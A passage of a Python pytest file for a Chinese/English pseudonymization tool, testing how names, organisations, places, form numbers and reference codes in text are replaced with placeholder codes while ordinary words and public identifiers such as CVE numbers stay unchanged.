    "中间夹着标点": ["林·肯", "Fern-Gully", "P. Smith", "青·梧桐", "Hazel-nut", "Blue-ray", "Round-up", "灰/色", "宁-波", "Lark-spur"],
}


@pytest.mark.parametrize("text, part", [x for v in HALF_CODED.values() for x in v],
                         ids=[f"{k}-{i}" for k, v in HALF_CODED.items() for i in range(len(v))])
def test_dictionary_names_written_another_way(text, part):
    """简称全称、带不带尾巴、空格换行、全角半角、繁简、拼音英文名、连着别的名字（英文按大小写分开）、所有格、复数（s 留在外面）、夹着标点：
    名字整个换掉，不露一截。"""
    out = half(text)
    assert not exposed(out, part), out


@pytest.mark.parametrize("text", [x for v in HALF_KEPT.values() for x in v],
                         ids=[f"{k}-{i}" for k, v in HALF_KEPT.items() for i in range(len(v))])
def test_dictionary_names_do_not_reach_other_words(text):
    """长得像、连着、包着词典里的名字的别的词：词典里有这些名字和没有时换得一样（「Fern hills」是两个常用词，「白鷺洲」的「白鹭」不自己成词）。"""
    assert half(text) == half(text, Dictionary())


def test_dictionary_name_variants_keep_their_code():
    """换了写法的还是同一个代号；单写的姓不知道是谁，另给一个代号；复数的 s、行业留在一个代号里或外面都不露名字。"""
    p = Pseudonymizer(Codebook(), HALF, 1)
    out = p.final_check(p.apply("Fernhill Capital LLP 和 Fernhill-Capital、Fernhill's，Nair 和 Priya Nair，the Whitcombes"))
    assert out == "<公司1> 和 <公司1>、<公司1>'s,<姓名1> 和 <人物1>,the <姓名2>s"
    assert half("Ashgrove RC 周日 Roundhay 见") == "<机构2> 周日 <地点1> 见"          # 「RC」并进了跑团的代号（_units）


def test_words_of_a_public_brand_are_not_aliases():
    """列的名字里有人人都知道的牌子（「Kwik Fit Didsbury」）：牌子里的词不单独换（「Kwik Fit」照原样）。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [("公司", "Kwik Fit Didsbury")])
    assert p.final_check(p.apply("Kwik Fit 的发票")) == "Kwik Fit 的发票"


@pytest.mark.parametrize("text", ["依据：关于我的 f10，周明瀚说的", "（来自“关于我”里的 f3）", "按你的习惯 h2 定的", "f12、h3"])
def test_evidence_ids_are_not_names(text):
    """依据的编号（记住的事的编号：关于你 f1、你的习惯 h1）：本地模型列成账号、名字也不换，不当名字判断。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [("账号", "关于我的 f10"), ("账号", "f3"), ("账号", "你的习惯 h2"), ("号码", "f12")])
    out = p.final_check(p.apply(text))
    assert re.findall(r"[fh][0-9]+", out) == re.findall(r"[fh][0-9]+", text) and "账号" not in out
    assert p.scan(out, [("账号", "关于我的 f10"), ("号码", "h3")]) == out
    assert not plain_name("关于我的 f10") and not plain_name("h2")


def test_a_given_name_that_is_also_a_short_name_of_something_else():
    """认得的人的名和别的单位推出来的简称一样（「何思远」和「思远文化」的「思远」）：不知道说的是谁，自己一个代号，换回来还是「思远」；
    连着别的姓的是另一个人，整个换。"""
    d = Dictionary([("你", ["何思远"]), ("公司", ["思远文化"])])
    assert half("王思远是另一个人", d) == "<人物1>是另一个人"
    assert half("思远：我到了", d) == "<姓名1>:我到了"
    assert half("思远文化的合同", d) == "<公司1>的合同"
    assert half("思远：我到了", Dictionary([("你", ["何思远"])])) == "你:我到了"


def swap(text: str, entities=(), entries=(), pending=()) -> str:
    """换一段话（apply 再 final_check），返回换过的字。"""
    p = Pseudonymizer(Codebook(), Dictionary(list(entries), pending=list(pending)), 1, list(entities))
    return p.final_check(p.apply(text))


GROUP = [("人物", ["青栎"])]


@pytest.mark.parametrize("text, entities, entries, pending, out", [
    # 长的整个换：不管列成什么类、短的在词典哪一节、长的是列的、「待确认」里的还是词典里只有带人数的写法
    ("微信「青栎发货群」里说发了", [("机构", "青栎发货群")], GROUP, (), "微信「<机构1>」里说发了"),
    ("微信「青栎发货群」里说发了", [("项目", "青栎发货群")], [("公司", ["青栎"])], (), "微信「<项目1>」里说发了"),
    ("微信「青栎发货群」里说发了", [("账号", "青栎发货群")], GROUP, (), "微信「<账号1>」里说发了"),
    ("微信「青栎发货群」里说发了", (), GROUP, ["青栎发货群"], "微信「<其他1>」里说发了"),
    ("微信「青栎发货群」里说发了", (), [*GROUP, ("账号", ["青栎发货群(8)"])], (), "微信「<账号1>」里说发了"),
    ("青栎发货群(8)\n小周:发了", (), [*GROUP, ("账号", ["青栎发货群(8)"])], (), "<账号1>(8)\n小周:发了"),
    ("微信「青栎发货群」里说发了", [("机构", "青栎发货群（6）")], GROUP, (), "微信「<机构1>」里说发了"),
    ("青栎仓库今天盘点", [("地点", "青栎仓库")], GROUP, (), "<地点1>今天盘点"),
    ("青栎月度会定在周三", [("项目", "青栎月度会")], [("公司", ["青栎"])], (), "<项目1>定在周三"),
    ("林知夏工作室发了新品", [("公司", "林知夏工作室")], [("人物", ["林知夏"])], (), "<公司1>发了新品"),
    ("In the Brightfern Packers chat", [("项目", "Brightfern Packers")], [("人物", ["Brightfern"])], (), "In the <项目1> chat"),
    ("欧阳青梧下午到", [("人物", "欧阳青梧")], [("公司", ["青梧"])], (), "<人物1>下午到"),
    ("岚溪县青梧农业有限公司来收货", [("公司", "岚溪县青梧农业有限公司")], [("地点", ["岚溪县"]), ("公司", ["青梧"])], (), "<公司1>来收货"),
    ("宁湖实小发来通知", (), [("地点", ["宁湖"]), ("机构", ["宁湖实验小学"])], (), "<机构1>发来通知"),
    ("岚溪县文旅局来电话", (), [("地点", ["岚溪县"]), ("机构", ["岚溪县文化旅游局"])], (), "<机构1>来电话"),
    ("云栖人医里值班", (), [("地点", ["云栖"]), ("机构", ["云栖人民医院"])], (), "<机构1>里值班"),
    # 不整个换：只是交叉的、人名里有两个人的、「你」，长的不在这里的地方照常换短的；人数不是名字的一部分
    ("青栎说发了，青栎发货群也说了", [("机构", "青栎发货群")], GROUP, (), "<人物1>说发了,<机构1>也说了"),
    ("青栎的发货慢了", [("机构", "青栎发货群")], GROUP, (), "<人物1>的发货慢了"),
    ("李雷军来了", [("人物", "李雷")], [("人物", ["雷军"])], (), "<人物1>来了"),
    ("张薇李雷来了", [("人物", "张薇李雷")], [("人物", ["张薇"]), ("人物", ["李雷"])], (), "<人物1><人物2>来了"),
    ("老江远来了", [("人物", "老江远")], [("你", ["江远"])], (), "老你来了"),
    ("海燕幼时住过这里", (), [("人物", ["海燕"]), ("机构", ["海燕幼儿园"])], (), "<人物1>幼时住过这里"),
    ("枫林湾小区门口", (), [("地点", ["枫林湾"]), ("机构", ["枫林湾小学"])], (), "<地点1>小区门口"),
    ("青梧下午到", [("人物", "欧阳青梧")], [("公司", ["青梧"])], (), "<公司1>下午到"),
    ("宁湖的天气", (), [("地点", ["宁湖"]), ("机构", ["宁湖实验小学"])], (), "<地点1>的天气"),
    ("三(2)班家长会", [("机构", "三(2)班")], (), (), "<机构1>家长会"),
    ("张薇(2)说好", (), [("人物", ["张薇(2)"])], (), "<人物1>(2)说好"),
])
def test_a_long_name_is_not_split_by_a_shorter_dictionary_name(text, entities, entries, pending, out):
    """词典大了以后，长的单位、群、地方、项目名里有一截正好是词典里另一个名字：长的整个换成一个代号；群名后面的人数不算名字。"""
    assert swap(text, entities, entries, pending) == out


COUNTY = [("地点", ["岚溪", "岚溪县"])]


@pytest.mark.parametrize("text, entities, entries, out", [
    # 开头是词典里的地点的单位名：整个换成一个单位（程序按尾巴认的、列的、词典里的都一样）；村名规则不切开它
    ("岚溪县文化旅游局帮爸申请补贴", (), COUNTY, "<机构1>帮爸申请补贴"),
    ("岚溪县农业农村局帮爸申请补贴", (), COUNTY, "<机构1>帮爸申请补贴"),
    ("岚溪县农业农村局帮爸申请补贴", (), (), "<机构1>帮爸申请补贴"),
    ("岚溪县乡村振兴局来过", (), COUNTY, "<机构1>来过"),
    ("岚溪县人民法院寄来传票", (), COUNTY, "<机构1>寄来传票"),
    ("岚溪县公安局开证明", (), COUNTY, "<机构1>开证明"),
    ("岚溪县新村小学开学", (), COUNTY, "<机构1>开学"),
    ("岚溪县渔村民宿订好了", (), COUNTY, "<公司1>订好了"),
    ("岚溪县青禾农业有限公司来收货", (), COUNTY, "<公司1>来收货"),
    ("岚溪县街道办盖章", (), COUNTY, "<机构1>盖章"),
    ("岚溪县卫生服务中心打疫苗", (), COUNTY, "<机构1>打疫苗"),
    ("宁湖实小开家长会", (), [("地点", ["宁湖"])], "<机构1>开家长会"),
    ("栎溪一中放假", (), [("地点", ["栎溪"])], "<机构1>放假"),
    ("岚溪县文化旅游中心来电话", [("机构", "岚溪县文化旅游中心")], COUNTY, "<机构1>来电话"),
    ("岚溪县古村保护中心来过", [("机构", "岚溪县古村保护中心")], COUNTY, "<机构1>来过"),
    ("岚溪县小区物业管理处来过", [("机构", "岚溪县小区物业管理处")], COUNTY, "<机构1>来过"),
    ("他在岚溪县文化旅游局里值班", [("机构", "岚溪县文化旅游局")], [("地点", ["岚溪"])], "他在<机构1>里值班"),
    ("他在北辰农业农村局里值班", (), [("项目", ["北辰"])], "他在<机构1>里值班"),        # 分词分成「局里」
    # 不是单位：地名照换，不跟着单位走；没有名字的单位、平常的话不动
    ("岚溪县城里堵车", (), COUNTY, "<地点1>城里堵车"),
    ("岚溪县的米粉", (), COUNTY, "<地点1>的米粉"),
    ("回岚溪县了", (), COUNTY, "回<地点1>了"),
    ("寄到岚溪县瓶窑镇芦茨村37号", (), COUNTY, "寄到<地址1>"),
    ("去公安局办身份证", (), (), "去公安局办身份证"),
    ("医师办公室在三楼", (), (), "医师办公室在三楼"),
    ("俯瞰杜拜市中心", (), (), "俯瞰杜拜市中心"),
    ("送出政府核发的证件", (), (), "送出政府核发的证件"),
    ("农村医保怎么交", (), (), "农村医保怎么交"),
    ("周末回新村看看", (), (), "周末回新村看看"),
    ("古村落保护得很好", (), (), "古村落保护得很好"),
    ("他去法院了", (), (), "他去法院了"),
    ("局里有人找你", (), (), "局里有人找你"),
    ("他在所里加班", (), (), "他在所里加班"),
])
def test_a_place_at_the_start_of_a_unit_name(text, entities, entries, out):
    """单位全名的开头是词典里的地点（「岚溪县文化旅游局」）：整个换成一个单位代号；区县、村名的规则不把更长的单位名切开。"""
    assert swap(text, entities, entries) == out


@pytest.mark.parametrize("text, entries, out", [
    # 列成人物的小名和人人都知道的软件、牌子同名：指人的地方换
    ("周六带小米去游泳", (), "周六带<人物1>去游泳"),
    ("回来给小米买鞋", (), "回来给<人物1>买鞋"),
    ("小米今天发烧了", (), "<人物1>今天发烧了"),
    ("让小米早点睡", (), "让<人物1>早点睡"),
    ("说小周也想跟豆包玩", (), "说小周也想跟<人物1>玩"),
    ("豆包的作业还没写", (), "<人物1>的作业还没写"),
    ("Kimi has a swimming lesson on Saturday", (), "<人物1> has a swimming lesson on Saturday"),
    ("Picked up Kimi from school", (), "Picked up <人物1> from school"),
    ("Alexa's party is on Sunday", (), "<人物1>'s party is on Sunday"),
    ("小米说想吃面", [("人物", ["小米"])], "<人物1>说想吃面"),
    # 说的像是软件、牌子的地方也换：分不清，一律当是他
    ("小米手机降价了", (), "<人物1>手机降价了"),
    ("打开小米商城看看", (), "打开<人物1>商城看看"),
    ("问一下 Kimi 这个怎么写", (), "问一下 <人物1> 这个怎么写"),
    ("ask Kimi about it", (), "ask <人物1> about it"),
    ("Kimi app crashed again", (), "<人物1> app crashed again"),
    ("在豆包里问了一下", (), "在<人物1>里问了一下"),
    ("Claude Code 跑完了", (), "<人物1> Code 跑完了"),
    ("小米手机降价了", [("人物", ["小米"])], "<人物1>手机降价了"),
])
def test_a_nickname_that_is_also_a_brand(text, entries, out):
    """女儿的小名和软件同名（「小米」「豆包」「Kimi」）：本地模型列成人物、或者词典人物里有的，哪儿都换。"""
    ents = [("人物", n) for n in ("小米", "豆包", "Kimi", "Alexa", "Claude")]
    assert swap(text, ents, entries) == out


def test_kin_words_and_unlisted_brands_stay():
    """称呼列成人物也不换；没人列成人物的牌子不换。小名和牌子同名的，列成人物过的才送去判断（plain_name）。"""
    assert swap("妈妈说周六带小米去游泳", [("人物", "妈妈")]) == "妈妈说周六带小米去游泳"
    assert not plain_name("小米") and plain_name("小米", True) and plain_name("Kimi", True)
    assert not plain_name("妈妈", True) and not plain_name("朝阳", True)


@pytest.mark.parametrize("listed, text, out", [
    ("王芳🌸", "王芳说周五来", "<人物1>说周五来"),
    ("@王芳", "王芳说周五来", "<人物1>说周五来"),
    ("「王芳」", "王芳说周五来", "<人物1>说周五来"),
    ("王芳。", "王芳说周五来", "<人物1>说周五来"),
    ("王芳（Fiona）", "王芳说周五来,Fiona 也来", "<人物1>说周五来,<人物1> 也来"),
    ("Fiona Wang (王芳)", "王芳说周五来", "<人物1>说周五来"),
    ("王芳/Fiona", "Fiona 说周五来", "<人物1> 说周五来"),
    ("王芳 | 设计部", "王芳说周五来,设计部开会", "<人物1>说周五来,设计部开会"),
    ("王秀兰（妈妈）", "家人有王秀兰(妈妈)", "家人有<人物1>(妈妈)"),
    ("青栎发货群🚚", "青栎发货群里说发了", "<人物1>里说发了"),
])
def test_listed_spellings_that_differ_a_little(listed, text, out):
    """本地模型列的写法和文里的差一点（两头的符号、表情、一个写法里写着几个名字、后面带着身份部门）：还认得出来。"""
    assert swap(text, [("人物", listed)]) == out


@pytest.mark.parametrize("listed, text", [
    ("王芳 | 设计部", "设计部周五开会"), ("王秀兰（妈妈）", "妈妈说周五来"), ("「王芳」", "「好的」她回了"), ("王芳🌸", "🌸开了"),
    ("@王芳", "@所有人 周五开会"), ("Fiona Wang (王芳)", "Wang 是个常见的姓"), ("青栎发货群(6)", "一共 6 个人"),
    ("王芳 (设计部)", "设计部的人都来了"), ("设计部-王芳", "设计部周五开会"), ("王芳/Fiona", "和/或"), ("Rose (Design)", "Design review on Friday"),
])
def test_what_is_tidied_off_a_listed_name_is_not_a_name(listed, text):
    """从列的写法上去掉的符号、人数、身份部门、括号里不像名字的词，单独出现时不换。"""
    assert swap(text, [("人物", listed)]) == normalize(text)


def test_a_bracket_opened_inside_a_name_is_closed_with_it():
    """名字的写法里括号只开没合（对照表里记着「青栎发货群(8)」）：右括号跟着名字一起换，不留在外面。"""
    book = Codebook()
    book.code("账号", "青栎发货群(8)", 1)
    p = Pseudonymizer(book, Dictionary(), 2)
    assert p.final_check(p.apply("青栎发货群(8)\n小周:发了")) == "<账号1>\n小周:发了"


# ───────────── 官方表格的编号 ─────────────

@pytest.mark.parametrize("text,listed", [
    ("我要填 P85 表，离开英国用的", "P85"), ("HMRC 的 P85 和 SA100 都要交吗", "P85、SA100"), ("P85 表格", "P85 表格"), ("在「P85」表上写原因", "P85"), ("fill in form P85 online", "form P85"),
    ("P45/P60 找公司要", "P45/P60"), ("p60 上的数", "p60"), ("交 CT600 和 VAT100", "CT600、VAT100"), ("VAF1A 第 3 页", "VAF1A"), ("用 FLR(M) 还是 SET(LR)", "FLR(M)、SET(LR)"),
    ("我那份 P11D", "P11D"), ("DS-160 填完了，还要 I-20", "DS-160、I-20"), ("W-8BEN 给券商", "W-8BEN"), ("1040-NR 和 8843 表", "1040-NR、8843"), ("Form 1040 怎么填", "1040"), ("1099-INT", "1099-INT"),
    # 不在名单上的：紧挨着「表」「表格」「form」的才算
    ("填 A12 表", "A12"), ("表格 HX7 在哪儿下载", "HX7"), ("the QR5 form", "QR5"), ("R40 这张表", "R40"), ("W2 表找公司要", "W2"),
])
def test_official_forms_keep_their_numbers(text: str, listed: str):
    """官方表格的编号人人都一样：本地模型列成了单号、证件也不换，前面几轮编过代号的也不换。"""
    items = [(cat, v) for v in listed.split("、") for cat in ("单号", "证件")]
    want, book = normalize(text), Codebook()
    p = Pseudonymizer(book, Dictionary(), 1, items)
    assert p.apply(text) == p.final_check(want, items) == p.scan(want, items) == want and not book.codes
    for cat, v in items:
        book.code(cat, v, 1)
    assert Pseudonymizer(book, Dictionary(), 2).apply(text) == want


@pytest.mark.parametrize("text,listed,want", [
    ("储物柜 P60 的钥匙", "P60", "储物柜 <单号1> 的钥匙"), ("分机 P85", "P85", "分机 <单号1>"), ("Ext P85 找我", "P85", "Ext <单号1> 找我"), ("单号 SA100 发走了", "SA100", "单号 <单号1> 发走了"),
    ("在 P85 室", "P85", "在 <单号1> 室"), ("Flat P45", "P45", "Flat <单号1>"), ("取餐号 A07，表格放前台", "A07", "取餐号 <单号1>,表格放前台"),
    ("工号 A07 表格交了", "A07", "工号 <单号1> 表格交了"), ("A07 表示收到", "A07", "<单号1> 表示收到"), ("电表 A12 坏了", "A12", "电表 <单号1> 坏了"), ("停在 P2", "P2", "停在 <单号1>"), ("人在 W2", "W2", "人在 <单号1>"),
    ("尾号 1040", "1040", "尾号 <尾号1>"), ("门牌 1040", "1040", "门牌 <单号1>"), ("表格 1234", "1234", "表格 <单号1>"), ("桌号 45 填表", "45", "桌号 <单号1> 填表"),
    ("P85 2231 查一下", "P85 2231", "<单号1> 查一下"), ("P85-2231 查一下", "P85-2231", "<单号1> 查一下"), ("P85 表的回执号 K7-QPL-9", "K7-QPL-9", "P85 表的回执号 <单号1>"),
])
def test_short_numbers_that_are_not_forms(text: str, listed: str, want: str):
    """门牌、柜号、尾号、单号、分机这些短号码照旧换。"""
    assert Pseudonymizer(Codebook(), Dictionary(), 1, [("单号", listed)]).apply(text) == want


def test_visa_reference_words_stay():
    """GWF、UAN、CAS 这些是编号的叫法，人人一样：列成了项目、单号也不换，只换后面的号；网关靠这个词认出说的是他的签证（sensitive.cited）。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [("项目", "GWF"), ("单号", "GWF071234567"), ("单号", "UAN 3434-1234"), ("机构", "UKVI"), ("人物", "Cas")])
    assert p.apply("Your GWF number does not match，我填的是 GWF071234567") == "Your GWF number does not match,我填的是 <编号1>"
    assert p.apply("UKVI 给的 UAN 3434-1234") == "UKVI 给的 UAN <单号1>" and [s.n for s in p.spots(["Hi Cas,"])] == [1]


def test_a_form_number_in_the_dictionary_is_his():
    """词典里写了的（他管一个项目叫 P85）：照词典换。"""
    assert Pseudonymizer(Codebook(), Dictionary(entries=[("项目", ["P85"])]), 1).apply("P85 表") == "<项目1> 表"


def test_the_counting_script_keeps_up():
    """scripts/pseudonym_stats.py 改写了 rules()：这边加了参数它没跟上，跑不起来，几天没人知道。"""
    from scripts.pseudonym_stats import Counting
    p = Counting(Codebook(), D, 1)
    p.hits, p.forms = Counter(), defaultdict(set)
    p.apply("张三和张三说，平安银行的人打 07700 900123 找他")
    assert (p.hits["名字"], len(p.forms["名字"]), p.hits["不换"], sum(p.hits.values())) == (2, 1, 1, 4)


# ───────────── 分段的短编号 ─────────────

@pytest.mark.parametrize("text, want", [
    ("您的编号 KJT-26-11873 已受理", "您的编号 <编号1> 已受理"),
    ("信上写着 LRN/2026/0417，请保存", "信上写着 <编号1>,请保存"),
    ("ABC-1187-26 这一单", "<编号1> 这一单"),
    ("KJT–26–11873", "<编号1>"),
    ("BS/2026/0417 来信", "<编号1> 来信"),                       # 和标准号的字母一样，写法不像标准
    ("KJT-26-2011", "<编号1>"),
    ("HX24-1187-03", "<编号1>"),
    ("LRN/2026/041712", "<编号1>"),
    ("文件 KJT-26-11873.pdf", "文件 <编号1>.pdf"),
    ("（LRN/2026/0417）和 #KJT-26-11873", "(<编号1>)和 #<编号2>"),
    # 前后写着是编号的：一段数字、小写、像日期的也算
    ("参考号：HX-8821", "参考号:<编号1>"),
    ("参考号 BS-1187-26", "参考号 <编号1>"),
    ("学号 STU-2026-12", "学号 <编号1>"),
    ("Ref: HX/118", "Ref: <编号1>"),
    ("Reference\nQVN-26-118", "Reference\n<编号1>"),
    ("Case reference number: QVN-118", "Case reference number: <编号1>"),
    ("Your case (QVN-118) is open", "Your case (<编号1>) is open"),
    ("Your application QDR-26-3 has been received", "Your application <编号1> has been received"),
    ("case no. hbt-4471-b", "case no. <编号1>"),
    ("QDR-26-3 is your reference", "<编号1> is your reference"),
    ("QVN-26-118 这个案件怎么样了", "<编号1> 这个案件怎么样了"),
    ("REF-4471 和 INV-0386", "<编号1> 和 <编号2>"),
    ("Ref/2026/0417", "<编号1>"),
    ("Student ref. N26-0417-B", "Student ref. <编号1>"),
    ("Booking ref XK7-2QP", "Booking ref <编号1>"),
    # 数字打头的：旁边写着才算
    ("Reference No: 2026/LRN/0417", "Reference No: <编号1>"),
    ("编号 26-11873-KJT", "编号 <编号1>"),
])
def test_segmented_code(text, want):
    assert code(text) == want


@pytest.mark.parametrize("text", [
    # 漏洞、补丁、标准、协议、算法：人人都是这个号，前面写着「编号」也不换
    "漏洞编号 CVE-2024-3094", "CVE-2024-123456 影响 xz", "CWE-79", "RFC-9110 和 RFC/2119", "编号 ISO-9001-2015", "ISO/IEC-27001-2022", "ISO-8859-15",
    "标准 BS-EN-12464-1", "BS-EN-12464-1", "BS EN 12464-1:2021", "GB/T 7714-2015", "GB-2312-80", "Windows 更新 KB5034441 装不上", "补丁 KB-5034441",
    "SHA-512/256", "AES-128/256", "UTF-8/16", "HTTP/1.1", "IEEE-802-11", "FIPS-140-2",
    "Regulation (EU) 2016/679", "Directive 2004/38/EC", "SI 2020/1187 第 9 条", "MPEG-4-14496", "GB-T-7714-2015",
    # 型号、版本
    "RTX-4090 和 RTX-4090-24", "订单 RTX-4090", "GPT-4-1106 和 gpt-4o-2024-08-06", "qwen3-0.6b 和 qwen4-35b-a3b", "XPS-15-9530", "型号 WD-1187-2600",
    "model KDL-55-9000", "WH-1000XM5", "M4-16-512", "DDR5-5600-32", "XIAOMI-14-512", "SM-S938B-256", "26-KJT-1187", "版本 A-12-3456", "v1.2.3 和 3.13.0",
    # 日期、学年、尺寸、时区
    "build-2026-12-22", "REPORT-2026-12-22", "REL-2026-12", "FY-2026-27", "Q3-2026", "DEC-22-2026", "REPORT-12-2026", "A4-210-297", "GMT-08-00", "COVID-19", "24/7",
    # 代码里的
    "feature/LH-482", "LH-482 合了", "in case ABC-118 fails", "test case TC-1187", "error E-1187", "错误码 ERR-1187", "ticket fix-1187", "w3-12-1187", "EN-US",
    "MS17-010",
])
def test_not_a_segmented_code(text):
    assert code(text) == normalize(text)


@pytest.mark.parametrize("v", ["CVE-2024-3094", "ISO-9001-2015", "ISO 9001", "RFC 9110", "GB/T 7714-2015"])
def test_public_code_listed(v):
    """本地模型把人人都用的编号列成了单号：不换。"""
    assert code(f"文件里提到 {v}，照着做", [("单号", v)]) == f"文件里提到 {v},照着做"


def test_segmented_code_named_in_dictionary():
    """词典里有的、本地模型列了的：照词典的类别、列的类别。"""
    assert code("ABC-1187-26 的进度", dictionary=Dictionary(entries=(("项目", ("ABC-1187-26",)),))) == "<项目1> 的进度"
    assert code("CVE-2024-3094 的进度", dictionary=Dictionary(entries=(("项目", ("CVE-2024-3094",)),))) == "<项目1> 的进度"
    assert code("编号 KJT-26-11873", [("单号", "KJT-26-11873")]) == "编号 <单号1>"


# ───────────── 小店、中介的简称 ─────────────

@pytest.mark.parametrize("name, text, want", [
    ("远帆留学", "远帆留学说材料齐了。远帆那边让我周五去", "<公司1>说材料齐了。<公司1>那边让我周五去"),
    ("青禾月嫂", "青禾今天到，阿姨是青禾派的", "<公司1>今天到,阿姨是<公司1>派的"),
    ("青禾月嫂服务有限公司", "合同是青禾月嫂的，问过青禾了", "合同是<公司1>的,问过<公司1>了"),
    ("启航移民", "启航的顾问回我了", "<公司1>的顾问回我了"),
    ("杭州云舟签证中心", "云舟说下周出签", "<公司1>说下周出签"),
    ("蓝湖驾校", "去蓝湖练车", "去<公司1>练车"),
    ("渡岚婚庆", "渡岚的报价贵", "<公司1>的报价贵"),
    ("岚川租车", "车是岚川的", "车是<公司1>的"),
    ("明悦口腔", "明悦约了周三", "<公司1>约了周三"),
    ("Brightpath留学", "Brightpath 催材料", "<公司1> 催材料"),
    ("Brightpath Visas", "Brightpath called about it", "<公司1> called about it"),
    ("Larkfield Lettings", "Larkfield wants the deposit", "<公司1> wants the deposit"),
    ("Harrow Dental", "Harrow moved my check-up", "<公司1> moved my check-up"),
    ("Kestrel Immigration Ltd", "Kestrel sent the letter", "<公司1> sent the letter"),
    ("Tidewell Movers", "Tidewell come at nine", "<公司1> come at nine"),
])
def test_trade_names_shortened(name, text, want):
    assert code(text, [("公司", name)]) == want


@pytest.mark.parametrize("name, text", [
    # 剩下的那一截是平常的词、修饰的词、公开的名字
    ("配偶签证", "配偶要一起去"), ("学生签证", "学生要证明"), ("旅游签证", "旅游几天"), ("波兰签证", "去波兰玩"), ("雇主移民", "雇主写了信"), ("技术移民", "技术不错"),
    ("英国留学", "英国很冷"), ("海外留学", "海外经历"), ("长途搬家", "长途很累"), ("全屋装修", "全屋地暖"), ("二手中介", "二手车"), ("黑心中介", "太黑心"),
    ("汽车租赁", "汽车保险"), ("无痛口腔", "无痛的"), ("家庭教育", "家庭聚会"), ("法律咨询", "法律规定"), ("住房贷款", "住房紧张"), ("金牌月嫂", "拿了金牌"),
    ("废品回收", "废品太多"), ("人脸检测", "人脸识别"), ("异步编程", "异步任务"), ("实木家具", "实木地板"), ("重庆火锅", "重庆很热"), ("美好家政", "美好的一天"),
    ("Student Visa", "the student is here, Student ID"), ("Dependant Visa", "Dependant name"), ("Private Tuition", "Private room"), ("Used Cars", "Used it. Cars are parked"),
    ("Swift Removals", "Swift is a language"), ("Brightpath Visas", "Visas are due and visas expire"), ("Tidewell Movers", "Movers come at nine"),
    # 简称夹在别的词里
    ("远帆留学", "一帆风顺，千帆远航"), ("青禾月嫂", "青禾苗长得好"),
])
def test_trade_words_left_alone(name, text):
    assert code(text, [("公司", name)]) == normalize(text)


# ───────────── 和平常的词同形的英文名：列出每一处（spots），是人的那几处换（settle）─────────────

def words(text, ordinary=(), listed=(), dictionary=Dictionary(), book=None, turn=1):
    """换完别的以后，列出来的样子；除了 ordinary 那几个编号，都当人名换掉的样子。"""
    p = Pseudonymizer(book or Codebook(), dictionary, turn, listed)
    text = p.final_check(p.apply(text))
    spots = p.spots([text])
    return "\n".join(row for row, _ in p.rows([text], [s for s in spots if s.n])), p.settle([text], spots, set(ordinary))[0]


@pytest.mark.parametrize("text, shown", [
    ("接手的 Will 说周五来，it will be sent in May", "接手的 【1 Will】 说周五来,it 【2 will】 be sent in 【3 May】"),
    ("Mark's date. MARK it, mark it\n这一行没有\nGrace period", "【1 Mark】's date. 【2 MARK】 it, 【3 mark】 it\n【4 Grace】 period"),
    ("中介May催我，cv_will_2.pdf", "中介【1 May】催我,cv_【2 will】_2.pdf"),
    ("Don't ask, we'll see. https://may.example.com/will", ""),                      # don't 不是 Don，网址里的不问
    ("Markham 的 willing 和 Mayor", ""),
    ("同事 Priya 说她请假，Priya 不在；老师 Austin 说作业多，Austin 很热", "同事 【1 Priya】 说她请假,【2 Priya】 不在;老师 【3 Austin】 说作业多,【4 Austin】 很热"),
    ("客服 WhatsApp 找我", ""),
    ("【1 Will】=平常的词", "[1 【1 Will】]=平常的词"),                                # 仿着编号写的
    ("Dr Stone said the stone was cold", "Dr Stone said the 【1 stone】 was cold"),       # 带着称呼的不用问
    ("Dr Stone rang", ""),
    ("The point is clear", ""),                                                      # 平常的词，也没有人叫这个
    ("Dr Point is out. The point is clear", "Dr Point is out. The 【1 point】 is clear"),   # 有人姓这个，才问
])
def test_every_place_a_name_may_be_a_word(text, shown):
    assert words(text)[0] == shown


@pytest.mark.parametrize("text, ordinary, out", [
    ("接手的 Will 说周五来，it will be sent, WILL 知道", (2,), "接手的 <姓名1> 说周五来,it will be sent, <姓名1> 知道"),
    ("Mark让Grace去拿，mark the date", (3,), "<姓名1>让<姓名2>去拿,mark the date"),
    ("Mark's email", (), "<姓名1>'s email"),
    ("Grace Okafor 来电", (), "<人物1> 来电"),                                       # 连着写的姓一起换
    ("Will Stone rang", (), "<人物1> rang"),
    ("Will Stone rang", (2,), "<姓名1> Stone rang"),
    ("看 cv_will_harding2.pdf", (), "看 <账号1>.pdf"),
    ("M. Stone signed", (), "<人物1> signed"),
    ("Rose-Marie Page said", (), "<人物1> said"),
    ("Will Monday work?", (1,), "Will Monday work?"),
    ("Will Monday work?", (), "<姓名1> Monday work?"),
    ("Dr Stone said the stone was cold", (1,), "Dr <姓名1> said the stone was cold"),
    ("同事 Priya 说她请假", (), "同事 <人物1> 说她请假"),
    # 同一个词别处有一处是人：大写开头的也当人；像月份的、英文句子里的、小写的照模型说的
    ("银行的 Chase 接的电话，Chase 给我的案件号，we will chase it", (2, 3, 4), "银行的 <姓名1> 接的电话,<姓名1> 给我的案件号,we will chase it"),
    ("June 说 14 June 停在这，June 2025 出发", (2, 3), "<姓名1> 说 14 June 停在这,June 2025 出发"),
    ("Dean 休假了，Dean of Research 要签字", (2,), "<姓名1> 休假了,Dean of Research 要签字"),
    ("Chase 的信用卡", (1,), "Chase 的信用卡"),
    ("【1 Bill】=平常的词，Bill 来过", (1,), "【1 <姓名1>】=平常的词,<姓名1> 来过"),
    # 小写的，自成一小句的也算像名字
    ("Rusty 问价，hey its real, rusty. the rusty wheel", (2, 3), "<姓名1> 问价,hey its real, <姓名1>. the rusty wheel"),
    ("Will 约周三\nthanks,\nwill x\nit will be fine", (2, 3), "<姓名1> 约周三\nthanks,\n<姓名1> x\nit will be fine"),
    ("May 说 3rd May 见，May 5 也行，3 May", (2, 3, 4), "<姓名1> 说 3rd May 见,May 5 也行,3 May"),
])
def test_only_the_places_that_are_people_are_replaced(text, ordinary, out):
    assert words(text, ordinary)[1] == out


@pytest.mark.parametrize("text, ordinary, out", [
    ("thanks, Will", (), "thanks, <人物1>"),
    ("Kind regards,\nWill", (), "Kind regards,\n<人物1>"),
    ("Turner, Will (Finance)", (), "<姓名1>, <人物1> (Finance)"),          # 姓不是平常的词：换代号时先换了
    ("Love,\nWill x", (1,), "Love,\n<人物1> x"),
    ("Will & Sarah", (), "<人物2> & <人物1>"),
    ("Will said he will", (2,), "<人物1> said he will"),
